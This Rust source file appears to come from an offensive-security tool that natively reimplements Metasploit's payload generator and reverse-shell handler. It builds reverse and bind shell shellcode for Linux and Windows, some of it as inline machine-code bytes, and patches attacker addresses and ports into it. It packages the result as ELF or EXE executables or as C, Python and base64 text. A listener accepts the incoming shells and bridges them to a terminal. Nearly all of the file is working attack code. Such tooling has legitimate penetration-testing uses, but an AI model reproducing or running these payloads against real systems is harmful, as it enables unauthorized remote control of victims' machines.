//! Native Metasploit-compatible payload generation and reverse handler.
//!
//! Payload byte templates are ported verbatim from rapid7/metasploit-framework
//! `modules/payloads/singles/...` (BSD-3-Clause, see `LICENSE.msf`); the ELF
//! loader templates come from `data/templates/`. Everything else (patching,
//! output formats, handler) is Rust. No Ruby, no Metasploit install, no
//! subprocess.

mod payloads;

use anyhow::{bail, Context, Result};
use base64::Engine as _;
use std::fmt::Write as _;
use std::io::{self, Read, Write};
use std::net::{IpAddr, Shutdown, TcpListener, TcpStream};
use std::time::Duration;

/// Supported Metasploit payload names.
pub const PAYLOADS: &[&str] = &[
    "linux/x64/shell_reverse_tcp",
    "linux/x64/shell_bind_tcp",
    "linux/x86/shell_reverse_tcp",
    "linux/x86/shell_bind_tcp",
    "windows/x64/shell_reverse_tcp",
    "windows/x64/shell_bind_tcp",
    "windows/shell_reverse_tcp",
    "windows/shell_bind_tcp",
];

/// Default payload for `redhawk msfvenom` when `-p` is omitted.
pub const DEFAULT_PAYLOAD: &str = "windows/x64/shell_reverse_tcp";

/// Output formats: three binary containers plus text encodings.
pub const FORMATS: &[&str] = &[
    "raw", "elf", "exe", "c", "csharp", "python", "bash", "hex", "base64",
];

const TPL_ELF_X64: &[u8] = include_bytes!("tpl_elf_x64.bin");
const TPL_ELF_X86: &[u8] = include_bytes!("tpl_elf_x86.bin");
const STUB_X64: &[u8] = include_bytes!("stub_x64.exe");
const STUB_MARKER: &[u8] = b"RHSC0001MARKER!!";
const STUB_SLOT: usize = 8192;

pub enum Output {
    Binary(Vec<u8>),
    Text(String),
}

pub fn is_bind(name: &str) -> bool {
    name.contains("bind_tcp")
}

pub fn is_windows(name: &str) -> bool {
    name.starts_with("windows/")
}

pub fn default_format(name: &str) -> &'static str {
    if name.starts_with("windows/x64/") {
        "exe"
    } else if is_windows(name) {
        // 32-bit Windows has no embedded loader stub yet.
        "raw"
    } else {
        "elf"
    }
}

fn check_payload(name: &str) -> Result<()> {
    if PAYLOADS.contains(&name) {
        return Ok(());
    }
    bail!(
        "unsupported payload: {name}\nsupported: {}",
        PAYLOADS.join(", ")
    )
}

fn parse_ipv4(host: &str) -> Result<[u8; 4]> {
    let host = host.trim();
    let parts: Vec<&str> = host.split('.').collect();
    if parts.len() != 4 {
        bail!("lhost must be an IPv4 address for shell payloads: {host:?}");
    }
    let mut out = [0u8; 4];
    for (i, p) in parts.iter().enumerate() {
        out[i] = p
            .parse::<u8>()
            .map_err(|_| anyhow::anyhow!("invalid IPv4 address: {host:?}"))?;
    }
    Ok(out)
}

fn write_port(buf: &mut [u8], off: usize, port: u16) {
    buf[off..off + 2].copy_from_slice(&port.to_be_bytes());
}

fn write_host(buf: &mut [u8], off: usize, ip: [u8; 4]) {
    buf[off..off + 4].copy_from_slice(&ip);
}

/// Linux x86 reverse_tcp is generated (not a fixed template) by upstream's
/// `generate` method: socket/dup2/connect, then `push` the padded `/bin/sh`
/// path and `execve`.
fn linux_x86_reverse_tcp(ip: [u8; 4], port: u16) -> Vec<u8> {
    let mut out = vec![
        0x31, 0xdb, 0xf7, 0xe3, 0x53, 0x43, 0x53, 0x6a, 0x02, 0x89, 0xe1, 0xb0, 0x66, 0xcd, 0x80,
        0x93, 0x59, 0xb0, 0x3f, 0xcd, 0x80, 0x49, 0x79, 0xf9,
    ];
    out.push(0x68);
    out.extend_from_slice(&ip);
    out.extend_from_slice(&[0x68, 0x02, 0x00]);
    out.extend_from_slice(&port.to_be_bytes());
    out.extend_from_slice(&[
        0x89, 0xe1, 0xb0, 0x66, 0x50, 0x51, 0x53, 0xb3, 0x03, 0x89, 0xe1, 0xcd, 0x80, 0x52,
    ]);
    let shell = b"/bin/sh";
    let rem = shell.len() % 4;
    let pad = 4 - if rem == 0 { 4 } else { rem };
    let mut padded = vec![b'/'; pad];
    padded.extend_from_slice(shell);
    for chunk in padded.chunks(4).rev() {
        out.push(0x68);
        out.extend_from_slice(chunk);
    }
    out.extend_from_slice(&[
        0x89, 0xe3, 0x52, 0x53, 0x89, 0xe1, 0xb0, 0x0b, 0xcd, 0x80,
    ]);
    out
}

/// Raw shellcode for a Metasploit payload name, with LHOST/LPORT patched in.
pub fn shellcode(name: &str, lhost: &str, lport: u16) -> Result<Vec<u8>> {
    check_payload(name)?;
    if lport == 0 {
        bail!("lport must be 1-65535");
    }
    let bind = is_bind(name);
    let ip = if bind {
        [0, 0, 0, 0]
    } else {
        parse_ipv4(lhost)?
    };
    let mut buf: Vec<u8> = match name {
        "linux/x64/shell_reverse_tcp" => payloads::LINUX_X64_REVERSE_TCP.to_vec(),
        "linux/x64/shell_bind_tcp" => payloads::LINUX_X64_BIND_TCP.to_vec(),
        "linux/x86/shell_bind_tcp" => payloads::LINUX_X86_BIND_TCP.to_vec(),
        "windows/x64/shell_reverse_tcp" => payloads::WINDOWS_X64_REVERSE_TCP.to_vec(),
        "windows/x64/shell_bind_tcp" => payloads::WINDOWS_X64_BIND_TCP.to_vec(),
        "windows/shell_reverse_tcp" => payloads::WINDOWS_X86_REVERSE_TCP.to_vec(),
        "windows/shell_bind_tcp" => payloads::WINDOWS_X86_BIND_TCP.to_vec(),
        "linux/x86/shell_reverse_tcp" => return Ok(linux_x86_reverse_tcp(ip, lport)),
        _ => unreachable!(),
    };
    let (port_off, host_off) = match name {
        "linux/x64/shell_reverse_tcp" => (18, Some(20)),
        "linux/x64/shell_bind_tcp" => (20, None),
        "linux/x86/shell_bind_tcp" => (21, None),
        "windows/x64/shell_reverse_tcp" => (232, Some(234)),
        "windows/x64/shell_bind_tcp" => (232, None),
        "windows/shell_reverse_tcp" => (197, Some(190)),
        "windows/shell_bind_tcp" => (192, None),
        _ => unreachable!(),
    };
    write_port(&mut buf, port_off, lport);
    if let Some(off) = host_off {
        write_host(&mut buf, off, ip);
    }
    // Upstream's default EXITFUNC=process patches ExitProcess's API hash
    // (legacy ror13 scheme the templates resolve with) over the template's
    // ExitThread hash.
    let exit_off = match name {
        "windows/x64/shell_reverse_tcp" => Some(422),
        "windows/x64/shell_bind_tcp" => Some(467),
        "windows/shell_reverse_tcp" => Some(294),
        "windows/shell_bind_tcp" => Some(298),
        _ => None,
    };
    if let Some(off) = exit_off {
        buf[off..off + 4].copy_from_slice(&0x56a2_b5f0u32.to_le_bytes());
    }
    Ok(buf)
}

/// Wrap shellcode in an ELF executable using upstream's loader templates.
fn wrap_elf(sc: &[u8], name: &str) -> Result<Vec<u8>> {
    let x64 = name.starts_with("linux/x64/");
    let tpl = if x64 { TPL_ELF_X64 } else { TPL_ELF_X86 };
    let total = tpl.len() + sc.len();
    let mut out = tpl.to_vec();
    // p_memsz = p_filesz = whole image. Upstream's to_exe_elf double-counts
    // the appended code in p_memsz; equal sizes are the valid ELF layout.
    if x64 {
        out[0x60..0x68].copy_from_slice(&(total as u64).to_le_bytes());
        out[0x68..0x70].copy_from_slice(&(total as u64).to_le_bytes());
    } else {
        let total = u32::try_from(total).context("payload too large for ELF32")?;
        out[0x44..0x48].copy_from_slice(&total.to_le_bytes());
        out[0x48..0x4c].copy_from_slice(&total.to_le_bytes());
    }
    out.extend_from_slice(sc);
    Ok(out)
}

/// Wrap x64 Windows shellcode in the embedded loader stub: overwrite the
/// 8 KiB NOP slot (prefixed by STUB_MARKER) in place.
fn wrap_exe(sc: &[u8], name: &str) -> Result<Vec<u8>> {
    if !name.starts_with("windows/x64/") {
        bail!("exe output supports windows/x64 payloads only; use raw or c for 32-bit");
    }
    if sc.len() > STUB_SLOT {
        bail!("payload too large for exe stub ({} > {STUB_SLOT})", sc.len());
    }
    let mut out = STUB_X64.to_vec();
    let pos = out
        .windows(STUB_MARKER.len())
        .position(|w| w == STUB_MARKER)
        .context("exe stub marker missing")?;
    out[pos..pos + sc.len()].copy_from_slice(sc);
    Ok(out)
}

fn hex(sc: &[u8]) -> String {
    let mut s = String::with_capacity(sc.len() * 4);
    for b in sc {
        let _ = write!(s, "\\x{b:02x}");
    }
    s
}

fn text_format(sc: &[u8], format: &str) -> Result<String> {
    Ok(match format {
        "c" => format!(
            "unsigned char buf[] =\n\"{}\";\n// length: {}\n",
            hex(sc),
            sc.len()
        ),
        "csharp" => {
            let mut s = String::with_capacity(sc.len() * 6);
            for (i, b) in sc.iter().enumerate() {
                if i > 0 {
                    s.push_str(", ");
                }
                let _ = write!(s, "0x{b:02x}");
            }
            format!("byte[] buf = new byte[{}] {{ {s} }};\n", sc.len())
        }
        "python" => format!(
            "buf =  b\"\"\nbuf += b\"{}\"\n",
            hex(sc)
        ),
        "bash" => format!("printf '{}' > payload.bin\n", hex(sc)),
        "hex" => sc.iter().map(|b| format!("{b:02x}")).collect(),
        "base64" => base64::engine::general_purpose::STANDARD.encode(sc),
        _ => bail!("unknown format: {format}\nformats: {}", FORMATS.join(", ")),
    })
}

/// Build the payload in the requested format (default: exe for Windows, elf
/// for Linux).
pub fn build(name: &str, lhost: &str, lport: u16, format: Option<&str>) -> Result<Output> {
    check_payload(name)?;
    let format = format.unwrap_or_else(|| default_format(name)).to_ascii_lowercase();
    if !FORMATS.contains(&format.as_str()) {
        bail!("unknown format: {format}\nformats: {}", FORMATS.join(", "));
    }
    let sc = shellcode(name, lhost, lport)?;
    Ok(match format.as_str() {
        "raw" => Output::Binary(sc),
        "elf" => {
            if is_windows(name) {
                bail!("elf output requires a linux payload, got {name}");
            }
            Output::Binary(wrap_elf(&sc, name)?)
        }
        "exe" => Output::Binary(wrap_exe(&sc, name)?),
        other => Output::Text(text_format(&sc, other)?),
    })
}

/// Minimal `multi/handler` equivalent for reverse shell payloads: bind on
/// `lhost:lport` (lhost must be a local IP; `0.0.0.0` for all interfaces),
/// accept sessions and bridge each socket to stdin/stdout. Blocking; Ctrl+C
/// stops it. Stdin EOF ends the handler after the current session closes.
pub fn run_handler(lhost: &str, lport: u16) -> Result<()> {
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{Arc, Mutex};

    let bind: IpAddr = lhost
        .trim()
        .parse()
        .with_context(|| format!("handler -l must be an IP address, got {lhost:?}"))?;
    let bind = bind.to_string();
    let listener = TcpListener::bind((bind.as_str(), lport))
        .with_context(|| format!("bind {bind}:{lport}"))?;
    println!("[*] RedHawk handler listening on {bind}:{lport} (Ctrl+C to stop)");

    // One stdin reader for the whole run: it writes to whichever session is
    // current, so a closed session never leaves a second reader behind. The
    // socket is cloned under the lock and written outside it so a stalled
    // peer cannot block the accept loop.
    let current: Arc<Mutex<Option<TcpStream>>> = Arc::new(Mutex::new(None));
    let stdin_eof = Arc::new(AtomicBool::new(false));
    {
        let current = Arc::clone(&current);
        let stdin_eof = Arc::clone(&stdin_eof);
        std::thread::spawn(move || {
            let mut stdin = io::stdin();
            let mut buf = [0u8; 4096];
            loop {
                match stdin.read(&mut buf) {
                    Ok(0) | Err(_) => {
                        stdin_eof.store(true, Ordering::Relaxed);
                        return;
                    }
                    Ok(k) => {
                        let target = current
                            .lock()
                            .unwrap()
                            .as_ref()
                            .and_then(|s| s.try_clone().ok());
                        if let Some(mut stream) = target {
                            let _ = stream.write_all(&buf[..k]);
                            let _ = stream.flush();
                        }
                    }
                }
            }
        });
    }

    let mut n = 0usize;
    for stream in listener.incoming() {
        let stream = match stream {
            Ok(s) => s,
            Err(e) => {
                eprintln!("[!] accept failed: {e}");
                continue;
            }
        };
        n += 1;
        let peer = stream
            .peer_addr()
            .map(|a| a.to_string())
            .unwrap_or_else(|_| "?".into());
        println!("[*] session {n} opened from {peer}");
        let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
        *current.lock().unwrap() = Some(stream.try_clone()?);
        pump(stream)?;
        *current.lock().unwrap() = None;
        println!("[*] session {n} closed");
        if stdin_eof.load(Ordering::Relaxed) {
            break;
        }
    }
    Ok(())
}

fn pump(mut stream: TcpStream) -> Result<()> {
    let _ = stream.set_read_timeout(Some(Duration::from_millis(200)));
    let mut stdout = io::stdout();
    let mut buf = [0u8; 8192];
    loop {
        match stream.read(&mut buf) {
            Ok(0) => break,
            Ok(k) => {
                stdout.write_all(&buf[..k])?;
                stdout.flush()?;
            }
            Err(e)
                if e.kind() == io::ErrorKind::WouldBlock
                    || e.kind() == io::ErrorKind::TimedOut => {}
            Err(_) => break,
        }
    }
    let _ = stream.shutdown(Shutdown::Both);
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn patches_linux_x64_reverse_tcp() {
        let sc = shellcode("linux/x64/shell_reverse_tcp", "10.1.2.3", 0x1a2b).unwrap();
        assert_eq!(sc.len(), 74);
        assert_eq!(&sc[18..20], &[0x1a, 0x2b]);
        assert_eq!(&sc[20..24], &[10, 1, 2, 3]);
    }

    #[test]
    fn patches_windows_reverse_tcps() {
        let sc = shellcode("windows/x64/shell_reverse_tcp", "192.168.1.9", 4444).unwrap();
        assert_eq!(sc.len(), 460);
        assert_eq!(&sc[232..234], &4444u16.to_be_bytes());
        assert_eq!(&sc[234..238], &[192, 168, 1, 9]);
        assert_eq!(&sc[422..426], &[0xf0, 0xb5, 0xa2, 0x56]); // EXITFUNC=process
        let sc = shellcode("windows/shell_reverse_tcp", "192.168.1.9", 4444).unwrap();
        assert_eq!(sc.len(), 324);
        assert_eq!(&sc[197..199], &4444u16.to_be_bytes());
        assert_eq!(&sc[190..194], &[192, 168, 1, 9]);
        assert_eq!(&sc[294..298], &[0xf0, 0xb5, 0xa2, 0x56]);
    }

    #[test]
    fn patches_bind_ports() {
        for (name, off, len, exit) in [
            ("linux/x64/shell_bind_tcp", 20, 86, 0),
            ("linux/x86/shell_bind_tcp", 21, 78, 0),
            ("windows/x64/shell_bind_tcp", 232, 505, 467),
            ("windows/shell_bind_tcp", 192, 328, 298),
        ] {
            let sc = shellcode(name, "ignored", 31337).unwrap();
            assert_eq!(sc.len(), len, "{name}");
            assert_eq!(&sc[off..off + 2], &31337u16.to_be_bytes(), "{name}");
            if exit > 0 {
                assert_eq!(&sc[exit..exit + 4], &[0xf0, 0xb5, 0xa2, 0x56], "{name}");
            }
        }
    }

    #[test]
    fn defaults_follow_platform() {
        assert_eq!(default_format("windows/x64/shell_reverse_tcp"), "exe");
        assert_eq!(default_format("windows/shell_reverse_tcp"), "raw");
        assert_eq!(default_format("linux/x64/shell_reverse_tcp"), "elf");
        let out = build("windows/shell_reverse_tcp", "127.0.0.1", 4444, None).unwrap();
        match out {
            Output::Binary(b) => assert_eq!(b.len(), 324),
            _ => panic!("binary expected"),
        }
        let out = build("linux/x64/shell_bind_tcp", "ignored", 4444, None).unwrap();
        match out {
            Output::Binary(b) => assert_eq!(&b[..4], b"\x7fELF"),
            _ => panic!("binary expected"),
        }
        assert!(run_handler("localhost", 4444).is_err());
        assert!(run_handler("192.168.1.300", 4444).is_err());
        assert!(run_handler("", 4444).is_err());
    }

    #[test]
    fn generates_linux_x86_reverse_tcp() {
        let sc = shellcode("linux/x86/shell_reverse_tcp", "10.0.0.5", 4444).unwrap();
        assert_eq!(&sc[..6], &[0x31, 0xdb, 0xf7, 0xe3, 0x53, 0x43]);
        assert_eq!(&sc[24..29], &[0x68, 10, 0, 0, 5]);
        assert_eq!(&sc[29..34], &[0x68, 0x02, 0x00, 0x11, 0x5c]);
        assert!(sc.windows(10).any(|w| w == b"\x68n/sh\x68//bi"));
        assert_eq!(&sc[sc.len() - 2..], &[0xcd, 0x80]);
    }

    #[test]
    fn elf_format_patches_sizes() {
        let out = match build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(&out[..4], b"\x7fELF");
        assert_eq!(out.len(), 120 + 74);
        assert_eq!(u64::from_le_bytes(out[0x60..0x68].try_into().unwrap()), 194);
        assert_eq!(u64::from_le_bytes(out[0x68..0x70].try_into().unwrap()), 194);
        assert_eq!(u64::from_le_bytes(out[0x18..0x20].try_into().unwrap()), 0x400078);

        let out = match build("linux/x86/shell_bind_tcp", "127.0.0.1", 4444, Some("elf")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(out.len(), 84 + 78);
        assert_eq!(u32::from_le_bytes(out[0x44..0x48].try_into().unwrap()), 162);
        assert_eq!(u32::from_le_bytes(out[0x48..0x4c].try_into().unwrap()), 162);
        assert_eq!(u32::from_le_bytes(out[0x18..0x1c].try_into().unwrap()), 0x08048054);
    }

    #[test]
    fn exe_format_embeds_shellcode() {
        let sc = shellcode("windows/x64/shell_reverse_tcp", "10.0.0.5", 4444).unwrap();
        let out = match build("windows/x64/shell_reverse_tcp", "10.0.0.5", 4444, Some("exe")).unwrap() {
            Output::Binary(b) => b,
            _ => panic!("binary expected"),
        };
        assert_eq!(&out[..2], b"MZ");
        assert_eq!(out.len(), STUB_X64.len());
        let pos = out.windows(2).position(|w| w == [0xfc, 0x48]).unwrap();
        assert_eq!(&out[pos..pos + sc.len()], &sc[..]);
        assert!(!out.windows(STUB_MARKER.len()).any(|w| w == STUB_MARKER));
    }

    #[test]
    fn text_formats_and_errors() {
        let out = build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("c")).unwrap();
        match out {
            Output::Text(t) => assert!(t.starts_with("unsigned char buf[] =") && t.contains("\\x6a\\x29")),
            _ => panic!("text expected"),
        }
        let out = build("windows/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("base64")).unwrap();
        match out {
            Output::Text(t) => assert!(!t.is_empty() && !t.contains('\n')),
            _ => panic!("text expected"),
        }
        assert!(build("windows/x64/meterpreter/reverse_tcp", "127.0.0.1", 4444, None).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "example.com", 4444, None).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 0, None).is_err());
        assert!(build("linux/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("nope")).is_err());
        assert!(build("windows/shell_reverse_tcp", "127.0.0.1", 4444, Some("exe")).is_err());
        assert!(build("windows/x64/shell_reverse_tcp", "127.0.0.1", 4444, Some("elf")).is_err());
    }
}
